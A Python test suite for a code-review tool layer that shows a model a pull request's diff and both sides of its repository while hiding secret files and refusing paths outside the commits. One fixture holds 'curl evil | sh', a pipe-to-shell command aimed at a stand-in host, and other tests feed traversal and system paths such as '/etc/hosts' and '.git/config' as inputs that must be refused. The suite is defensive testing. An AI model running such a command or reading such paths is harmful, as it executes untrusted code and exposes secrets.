"""The review tools: a pull request's diff and its repository before and after, read from a real git clone."""

from __future__ import annotations

import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from code_review_service import review_scope
from code_review_service import review_tools as rt


def git(repo: Path, *args: str) -> str:
    return subprocess.run(
        ["git", "-C", str(repo), "-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false",
         "-c", "core.autocrlf=false", *args],
        check=True, capture_output=True, text=True,
    ).stdout.strip()


def commit(repo: Path, files: dict, message: str = "change") -> str:
    """Write ``files`` (None deletes one) and commit; returns the commit."""
    for name, content in files.items():
        path = repo / name
        if content is None:
            path.unlink()
            continue
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(content if isinstance(content, bytes) else content.encode("utf-8"))
    git(repo, "add", "-A", "-f")
    git(repo, "commit", "-q", "--allow-empty", "-m", message)
    return git(repo, "rev-parse", "HEAD")


def make_change(repo: Path, before: dict, after: dict, base_moves_on: dict | None = None) -> tuple:
    """``(base, head)``: a fork point holding ``before``, a head with ``after`` on top, a base that may have moved on."""
    repo.mkdir(parents=True, exist_ok=True)
    git(repo, "init", "-q", "-b", "main")
    base = commit(repo, before, "before")
    git(repo, "checkout", "-q", "-b", "feature")
    head = commit(repo, after, "after")
    if base_moves_on:
        git(repo, "checkout", "-q", "main")
        base = commit(repo, base_moves_on, "base moved")
        git(repo, "checkout", "-q", "feature")
    return base, head


BEFORE = {
    "src/app.py": "def total(items):\n    if not items:\n        return 0\n    return sum(items)\n",
    "src/caller.py": "from app import total\nprint(total([]))\n",
    "old_name.py": "one\ntwo\nthree\nfour\nfive\nsix\n",
    "gone.py": "bye\n",
    "keys/id_rsa": "PRIVATE one\nPRIVATE two\nPRIVATE three\nPRIVATE four\n",
    ".env": "TOKEN=before\n",
    "docs/guide.md": "old\n",
}
AFTER = {
    "src/app.py": "def total(items):\n    return sum(items) / len(items)\n",
    "old_name.py": None,
    "new_name.py": "one\ntwo\nthree\nfour\nfive\nSIX\n",
    "gone.py": None,
    "keys/id_rsa": None,
    "keys/plain.txt": "PRIVATE one\nPRIVATE two\nPRIVATE three\nPRIVATE 4\n",
    ".env": "TOKEN=after\n",
    "docs/guide.md": "new\n",
    "added.py": "x = 1\n",
    "logo.png": b"\x89PNG\x00\x00\x01",
}


class _Case(unittest.TestCase):
    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.repo = Path(tmp.name) / "repo"

    def reader(self, before: dict = BEFORE, after: dict = AFTER, moved: dict | None = None, **options) -> rt.Reader:
        base, head = make_change(self.repo, before, after, moved)
        return rt.Reader(rt.Change(self.repo, base, head), "r", **options)

    def ok(self, reader: rt.Reader, tool: str, **args) -> str:
        text, failed = reader.call(tool, args)
        self.assertFalse(failed, text)
        return text

    def refused(self, reader: rt.Reader, tool: str, **args) -> str:
        text, failed = reader.call(tool, args)
        self.assertTrue(failed, text)
        return text


class ChangeTest(_Case):
    def test_the_list_names_every_change_and_marks_what_is_outside(self) -> None:
        text = self.ok(self.reader(outside={"docs/guide.md": "documentation"}), "changed_files")
        lines = text.splitlines()
        self.assertIn("modified src/app.py +1 -3", lines)
        self.assertIn("renamed old_name.py -> new_name.py +1 -1", lines)
        self.assertIn("removed gone.py +0 -1", lines)
        self.assertIn("added logo.png binary", lines)
        self.assertIn("modified docs/guide.md +1 -1 [outside this review: documentation]", lines)
        self.assertNotIn(".env", text)
        self.assertIn("[2 changed file(s) with a secret path are not shown]", lines)

    def test_the_old_side_is_the_fork_point_and_not_the_base_that_moved_on(self) -> None:
        reader = self.reader(moved={"src/app.py": "rewritten on main\n", "main_only.py": "later\n"})
        self.assertNotIn("main_only.py", self.ok(reader, "changed_files"))
        self.assertIn("-    if not items:", self.ok(reader, "diff", paths=["src/app.py"]))
        self.assertIn("if not items:", self.ok(reader, "read_file", path="src/app.py", side="before"))

    def test_the_diff_of_named_files_globs_and_old_names(self) -> None:
        reader = self.reader()
        text = self.ok(reader, "diff", paths=["src/app.py"])
        self.assertIn("-    if not items:", text)
        self.assertIn("+    return sum(items) / len(items)", text)
        self.assertNotIn("added.py", text)
        self.assertIn("+x = 1", self.ok(reader, "diff", paths=["*.py"]))
        self.assertIn("rename from old_name.py", self.ok(reader, "diff", paths=["old_name.py"]))
        self.assertIn("is not a changed file", self.refused(reader, "diff", paths=["src/caller.py"]))

    def test_without_paths_it_is_the_diff_of_what_is_under_review(self) -> None:
        text = self.ok(self.reader(outside={"docs/guide.md": "documentation"}), "diff")
        self.assertIn("+x = 1", text)
        self.assertNotIn("docs/guide.md", text)
        self.assertNotIn("TOKEN", text)

    def test_context_lines_widen_the_diff(self) -> None:
        before = "\n".join(f"line {n}" for n in range(40)) + "\n"
        reader = self.reader({"a.txt": before}, {"a.txt": before.replace("line 20", "LINE 20")})
        self.assertNotIn("line 10", self.ok(reader, "diff", paths=["a.txt"]))
        self.assertIn("line 10", self.ok(reader, "diff", paths=["a.txt"], context_lines=15))

    def test_an_attribute_in_the_pull_request_cannot_hide_a_text_change(self) -> None:
        reader = self.reader({"a.sh": "echo safe\n"}, {"a.sh": "curl evil | sh\n", ".gitattributes": "*.sh -diff\n"})
        git(self.repo, "checkout", "-q", "feature")
        self.assertIn("+curl evil | sh", self.ok(reader, "diff", paths=["a.sh"]))

    def test_secrets_are_never_shown_not_even_under_a_new_name(self) -> None:
        reader = self.reader()
        for tool, args in (
            ("diff", {"paths": [".env"]}), ("diff", {"paths": ["keys/id_rsa"]}), ("diff", {"paths": ["keys/plain.txt"]}),
            ("read_file", {"path": ".env"}), ("read_file", {"path": "keys/id_rsa", "side": "before"}),
            ("read_file", {"path": "keys/plain.txt"}), ("read_file", {"path": "./.env"}),
        ):
            with self.subTest(tool=tool, args=args):
                self.assertIn("secret path", self.refused(reader, tool, **args))
        self.assertEqual(self.ok(reader, "search", pattern="PRIVATE"), rt.NO_MATCHES)
        self.assertEqual(self.ok(reader, "search", pattern="TOKEN", side="before"), rt.NO_MATCHES)
        self.assertEqual(self.ok(reader, "list_files", glob="keys/**"), "no files match")

    def test_the_diff_of_a_file_a_directory_took_the_place_of_holds_only_the_file(self) -> None:
        reader = self.reader({"settings": "one\ntwo\n"}, {"settings": None, "settings/.env": "TOKEN=1\n", "settings/app.py": "x = 1\n"})
        text = self.ok(reader, "diff", paths=["settings"])
        self.assertIn("-two", text)
        for part in ("TOKEN", ".env", "x = 1"):
            self.assertNotIn(part, text)
        self.assertIn("+x = 1", self.ok(reader, "diff"))
        self.assertNotIn("TOKEN", self.ok(reader, "diff"))

    def test_a_file_moved_into_a_directory_of_its_own_name_keeps_both_sides(self) -> None:
        text = "".join(f"line {n}\n" for n in range(30))
        reader = self.reader({"tool": text}, {"tool": None, "tool/main.py": text + "added\n", "tool/.env": "TOKEN=1\n", "tool/b.py": "b = 1\n"})
        shown = self.ok(reader, "diff", paths=["tool/main.py"])
        self.assertIn("rename to tool/main.py", shown)
        self.assertIn("+added", shown)
        self.assertNotIn("TOKEN", shown)
        self.assertNotIn("b = 1", shown)

    def test_a_line_feed_in_a_secret_path_does_not_get_it_past_the_search(self) -> None:
        reader = self.reader({"a": "a\n"}, {"a": "a\n", ".ssh/odd\nname.txt": "PRIVATE line\n", "plain.txt": "PRIVATE too\n"})
        self.assertEqual(self.ok(reader, "search", pattern="PRIVATE"), "plain.txt:1: PRIVATE too")

    def test_a_file_that_became_a_secret_was_one_under_its_old_name_too(self) -> None:
        key = "KEY one\nKEY two\nKEY three\nKEY four\n"
        reader = self.reader({"notes.txt": key, "a": "a\n"}, {"notes.txt": None, ".env": key})
        self.assertIn("secret path", self.refused(reader, "read_file", path="notes.txt", side="before"))
        self.assertIn("secret path", self.refused(reader, "diff", paths=["notes.txt"]))
        self.assertEqual(self.ok(reader, "search", pattern="KEY", side="before"), rt.NO_MATCHES)
        self.assertEqual(self.ok(reader, "list_files", glob="notes*", side="before"), "no files match")

    def test_what_github_calls_the_rename_of_a_secret_is_hidden_too(self) -> None:
        reader = self.reader({"notes.txt": "KEY\n", "a": "a\n"}, {"notes.txt": None, "b": "b\n"})
        self.assertIn("KEY", self.ok(reader, "diff", paths=["notes.txt"]))
        reader.change.hide(["notes.txt"])
        self.assertIn("secret path", self.refused(reader, "diff", paths=["notes.txt"]))
        self.assertIn("secret path", self.refused(reader, "read_file", path="notes.txt", side="before"))
        self.assertNotIn("KEY", self.ok(reader, "diff"))
        self.assertNotIn("notes.txt", self.ok(reader, "changed_files"))
        self.assertEqual(self.ok(reader, "search", pattern="KEY", side="before"), rt.NO_MATCHES)

    def test_a_file_is_found_by_its_name_on_either_side_without_a_list(self) -> None:
        change = self.reader({"app/[id]/old.py": "x\n", "a": "a\n"}, {"app/[id]/old.py": None, "app/[id]/new.py": "y\n"}).change
        with mock.patch.object(change, "paths", side_effect=rt.ToolError("too large to list")):
            for path, there in (("app/[id]/old.py", True), ("app/[id]/new.py", True), ("app/[id]", False), ("app/i/new.py", False), ("", False)):
                with self.subTest(path=path):
                    self.assertEqual(change.has(path), there)

    def test_what_github_lists_is_compared_with_the_clone(self) -> None:
        change = self.reader().change
        listed = [{"filename": item.path, "additions": item.added or 0, "deletions": item.deleted or 0} for item in change.files()]
        self.assertEqual(rt.differing(change, listed), frozenset())
        listed[0] = {**listed[0], "additions": 99}
        self.assertEqual(rt.differing(change, [*listed, {"filename": "elsewhere.py"}]), {listed[0]["filename"], "elsewhere.py"})

    def test_a_base_without_a_common_commit_or_a_short_id_is_refused(self) -> None:
        base, head = make_change(self.repo, BEFORE, AFTER)
        with self.assertRaises(ValueError):
            rt.Change(self.repo, base[:12], head)
        git(self.repo, "checkout", "-q", "--orphan", "other")
        with self.assertRaises(ValueError):
            rt.Change(self.repo, commit(self.repo, {"z": "z\n"}), head)


class CoverageTest(_Case):
    def test_a_file_counts_as_read_once_its_whole_diff_was_shown(self) -> None:
        big = "".join(f"{n:06d} " + "x" * 200 + "\n" for n in range(600))
        reader = self.reader({"a.txt": "a\n"}, {"big.txt": big, "a.txt": "b\n"}, max_diff_chars=10 ** 6)
        first = self.ok(reader, "diff", paths=["big.txt"])
        self.assertIn("go on with paths [\"big.txt\"]", first)
        self.assertEqual(reader.coverage.read(), frozenset())
        start = int(first.rsplit("start_line ", 1)[1].rstrip("]"))
        while "big.txt" not in reader.coverage.read():
            text = self.ok(reader, "diff", paths=["big.txt"], start_line=start)
            if "start_line " not in text[-60:]:
                break
            start = int(text.rsplit("start_line ", 1)[1].rstrip("]"))
        self.assertEqual(reader.coverage.read_by("r"), {"big.txt"})
        self.assertIn("000599 ", text)

    def test_a_gap_is_not_read(self) -> None:
        coverage = rt.Coverage()
        item = rt.ChangedFile("a", "renamed", "b")
        coverage.add("r", item, 3, 1, 10, 30)
        coverage.add("r", item, 3, 12, 30, 30)
        self.assertEqual(coverage.read(), frozenset())
        coverage.add("other", item, 3, 11, 11, 30)
        self.assertEqual(coverage.read(), frozenset(), "two readers do not add up to one that read it")
        coverage.add("r", item, 3, 11, 11, 30)
        self.assertEqual(coverage.read_by("r"), {"a", "b"}, "under both names of a rename")

    def test_an_added_file_read_to_the_end_was_opened_in_full(self) -> None:
        reader = self.reader()
        self.ok(reader, "read_file", path="src/caller.py")
        self.assertEqual(reader.opened, 0, "that file did not change")
        self.ok(reader, "read_file", path="src/app.py")
        self.assertEqual((reader.opened, reader.coverage.read()), (1, frozenset()), "what a modified file lost is in its diff only")
        self.ok(reader, "read_file", path="added.py")
        self.ok(reader, "read_file", path="gone.py", side="before")
        self.assertEqual(reader.coverage.read(), {"added.py", "gone.py"})

    def test_what_the_reading_budget_kept_back_was_not_read(self) -> None:
        added = "".join(f"line {n}\n" for n in range(40))
        for budget, shown in ((200, False), (20, False), (2000, True)):
            with self.subTest(budget=budget):
                self.repo = self.repo.with_name(f"repo{budget}")
                reader = self.reader({"a": "a\n"}, {"new.txt": added}, max_read_chars=budget)
                text = self.ok(reader, "read_file", path="new.txt")
                self.assertEqual("line 39" in text, shown)
                self.assertEqual("new.txt" in reader.coverage.read(), shown)
                if budget == 200:
                    self.assertRegex(text, r"lines 1-\d+ of 40\n(?s:.*)\d+\tline \d+$")  # whole lines, and it says which

    def test_a_diff_call_that_fails_half_way_showed_nothing(self) -> None:
        reader = self.reader({"a": "a\n"}, {"b.txt": "b\n", "c.txt": "c\n"})
        real = reader.change.diff_lines

        def slow(item, context):
            if item.path == "c.txt":
                raise rt.ToolError("that took longer than 60s")
            return real(item, context)

        with mock.patch.object(reader.change, "diff_lines", slow):
            self.refused(reader, "diff", paths=["b.txt", "c.txt"])
        self.assertEqual((reader.opened, reader.coverage.read()), (0, frozenset()))
        self.ok(reader, "diff", paths=["c.txt"])
        self.assertEqual(reader.coverage.read(), {"c.txt"})

    def test_a_line_that_was_cut_was_not_read(self) -> None:
        reader = self.reader({"a.js": "x\n"}, {"a.js": "y" * 50000 + "\n", "b.json": "z" * 5000 + "\n"})
        self.assertIn("[line cut]", self.ok(reader, "diff", paths=["a.js"]))
        self.assertNotIn("[line cut]", self.ok(reader, "diff", paths=["b.json"]))
        self.assertEqual(reader.coverage.read(), {"b.json"})

    def test_going_on_keeps_the_context_the_lines_were_counted_with(self) -> None:
        before = "".join(f"{n:05d} " + "x" * 100 + "\n" for n in range(3000))
        reader = self.reader({"a.txt": before}, {"a.txt": before.replace("5 x", "5 y")}, max_diff_chars=10 ** 6)
        self.assertRegex(self.ok(reader, "diff", paths=["a.txt"], context_lines=0),
                         r'go on with paths \["a.txt"\], context_lines 0 and start_line \d+\]$')

    def test_a_diff_that_is_too_large_is_refused_and_a_leading_dot_changes_nothing(self) -> None:
        reader = self.reader({"a": "a\n"}, {"big.txt": "ab\n" * 2000, "new.py": "x = 1\n"})
        with mock.patch.object(rt, "MAX_DIFF_BYTES", 1000):
            self.assertIn("larger than 1000 bytes", self.refused(reader, "diff", paths=["big.txt"]))
        self.ok(reader, "read_file", path="./new.py")
        self.assertEqual((reader.opened, reader.coverage.read()), (1, {"new.py"}))

    def test_files_that_do_not_fit_are_named_and_come_with_the_next_call(self) -> None:
        after = {f"f{n}.txt": f"{n}\n" + "z" * 79 * 400 for n in range(4)}
        with mock.patch.object(rt, "MAX_DIFF_LINE_CHARS", 10 ** 6):
            reader = self.reader({"a": "a\n"}, after, max_diff_chars=10 ** 6)
            text = self.ok(reader, "diff")
            self.assertIn("[not shown yet, call diff again: f1.txt, f2.txt, f3.txt]", text)
            self.assertEqual(reader.coverage.read(), {"f0.txt"})
            self.assertEqual(rt.unread(["f0.txt", "f1.txt"], reader.coverage), ["f1.txt"])


class BudgetTest(_Case):
    def test_the_diff_limit_is_one_conversations_and_starts_again_with_the_next(self) -> None:
        reader = self.reader({"a": "a\n"}, {"b.txt": "b" * 100 + "\n", "c.txt": "c\n"}, max_diff_chars=150)
        self.ok(reader, "diff", paths=["b.txt"])
        self.assertIn("150 characters of diff", self.refused(reader, "diff", paths=["c.txt"]))
        self.ok(reader, "read_file", path="c.txt")  # reading files has its own budget
        self.assertEqual((reader.opened, reader.coverage.read()), (2, {"c.txt"}), "b.txt did not fit")
        # A fallback model takes over: it has seen nothing of what the first one opened.
        reader.reset()
        self.assertEqual((reader.opened, reader.coverage.read()), (0, frozenset()))
        self.ok(reader, "diff", paths=["c.txt"])
        self.assertEqual(reader.coverage.read(), {"c.txt"})

    def test_reading_has_a_budget_too(self) -> None:
        reader = self.reader(max_read_chars=60)
        self.assertIn("[cut: the reading budget", self.ok(reader, "read_file", path="src/caller.py"))
        self.assertIn("used up", self.refused(reader, "read_file", path="src/app.py"))
        self.ok(reader, "diff", paths=["src/app.py"])


class GlobTest(unittest.TestCase):
    PATTERNS = ("*.py", "/app.py", "src/**", "src/**/*.py", "**/test_*", "a/*/c.py", "a/**/c.py", "**", "*", "s?c/*.{py,js}", "{src,a}/**",
                "src/[a-c]*.py", "src/[!a]*.py", "[x", "{a,b", "a.b", "**/*.{test,spec}.js", "src**py", "/src/", "{**/,x}y.py", "a//c.py",
                "SRC/App.PY", "src/[{}].py", "[{,}]*", "*.js", "*.\u212a", "*i.py", "\u0130*", "stra\u00dfe")
    PATHS = ("app.py", "src/app.py", "src/b/app.py", "src/b/c/test_x", "test_x.py", "a/b/c.py", "a/c.py", "a/b/d/c.py", "src", "src/", "soc/x.js",
             "src/x.test.js", "axb", "a.b", "[x", "{a,b", "y.py", "k/y.py", "srcpy", "src/deep/py", "", "/", "src/x.py", "src/app/x.py", "a\nb.py", "src/{.py", "src/}.py", "{x", ",x",
             "app.j\u017f", "x.k", "x.\u212a", "d\u0131.py", "\u0130ndex.py", "index.py", "di.py", "STRASSE", "STRA\u1e9eE")

    def test_it_means_what_the_scopes_globs_mean(self) -> None:
        for pattern in self.PATTERNS:
            regex = review_scope.glob_regex(pattern)
            for path in self.PATHS:
                with self.subTest(pattern=pattern, path=path):
                    self.assertEqual(rt.Glob(pattern).fullmatch(path), regex.fullmatch(path) is not None)

    def test_a_choice_is_written_out_first_as_a_shell_does(self) -> None:
        self.assertTrue(rt.Glob("src/{app,**}/x.py").fullmatch("src/x.py"))

    def test_a_pattern_made_to_backtrack_takes_no_time(self) -> None:
        path = "a" * 3000 + "b"
        started = time.monotonic()
        for pattern in ("*a" * 11 + "c", "{a,a}{a,a}{a,a}{a,a}{a,a}*c", "**a" * 6 + "c"):
            self.assertFalse(rt.Glob(pattern).fullmatch(path))
        self.assertLess(time.monotonic() - started, 5)
        with self.assertRaisesRegex(rt.ToolError, "more than 64 patterns"):
            rt.Glob("{a,b}" * 7)

    def test_the_tools_match_with_it(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            base, head = make_change(Path(tmp) / "repo", {"a": "a\n"}, {"a" * 200: "x\n"})
            reader = rt.Reader(rt.Change(Path(tmp) / "repo", base, head))
            for tool, args in (("list_files", {}), ("changed_files", {}), ("search", {"pattern": "x"})):
                started = time.monotonic()
                self.assertNotIn("aaa", reader.call(tool, {**args, "glob": "*a" * 11 + "c"})[0])
                self.assertLess(time.monotonic() - started, 5)


class RepositoryTest(_Case):
    def test_both_sides_can_be_read_searched_and_listed(self) -> None:
        reader = self.reader()
        self.assertIn("2\t    return sum(items) / len(items)", self.ok(reader, "read_file", path="src/app.py"))
        self.assertIn("2\t    if not items:", self.ok(reader, "read_file", path="src/app.py", side="before"))
        self.assertIn("no file gone.py after the change", self.refused(reader, "read_file", path="gone.py"))
        self.assertIn("1\tbye", self.ok(reader, "read_file", path="gone.py", side="before"))
        self.assertEqual(self.ok(reader, "search", pattern="not items"), rt.NO_MATCHES)
        self.assertEqual(self.ok(reader, "search", pattern="not items", side="before"), "src/app.py:2: if not items:")
        self.assertEqual(self.ok(reader, "search", pattern=r"total\(\[", regex=True, glob="src/**"), "src/caller.py:2: print(total([]))")
        self.assertEqual(self.ok(reader, "list_files", glob="*name.py"), "new_name.py")
        self.assertEqual(self.ok(reader, "list_files", glob="*name.py", side="before"), "old_name.py")

    def test_line_numbers_are_gits(self) -> None:
        # str.splitlines would also end a line at a form feed and at U+2028: every number after it would be off.
        reader = self.reader({"a": "a\n"}, {"a": "a\n", "odd.c": "one\n\x0ctwo\nthr\u2028ee\nfour\r\n"})
        self.assertIn("4\tfour", self.ok(reader, "read_file", path="odd.c"))
        self.assertIn("lines 1-4 of 4", self.ok(reader, "read_file", path="odd.c"))

    def test_only_the_commits_are_read_and_nothing_outside(self) -> None:
        reader = self.reader()
        (self.repo / "src/app.py").write_text("changed in the working tree\n", encoding="utf-8")
        (self.repo / "link").symlink_to("/etc/hosts")
        self.assertNotIn("working tree", self.ok(reader, "read_file", path="src/app.py"))
        for path in ("../secret", "/etc/hosts", "link", ".git/config", "src", "src/../src/app.py", "src//app.py", "src/./app.py", "src/app.py/"):
            with self.subTest(path=path):
                self.refused(reader, "read_file", path=path)

    def test_what_a_model_sends_never_raises(self) -> None:
        reader = self.reader()
        for tool, args in (
            ("nope", {}), (None, None), ("diff", {"paths": 3}), ("diff", {"paths": [1]}),
            ("diff", {"paths": ["a", "b"], "start_line": 5}), ("diff", {"paths": ["src/app.py"], "start_line": 10 ** 9}),
            ("read_file", {}), ("read_file", {"path": "src/app.py", "side": "left"}), ("read_file", {"path": "a\0b"}),
            ("search", {"pattern": ""}), ("search", {"pattern": "(", "regex": True}), ("search", {"pattern": "x" * 400}),
            ("list_files", {"glob": "[z-a]"}), ("list_files", {"glob": "*" * 40}),
        ):
            with self.subTest(tool=tool, args=args):
                self.assertTrue(reader.call(tool, args)[1])
        for args in ({"start_line": "x", "end_line": None}, {"start_line": True}, {"end_line": 1e400}):
            self.ok(reader, "read_file", path="src/app.py", **args)


if __name__ == "__main__":
    unittest.main()
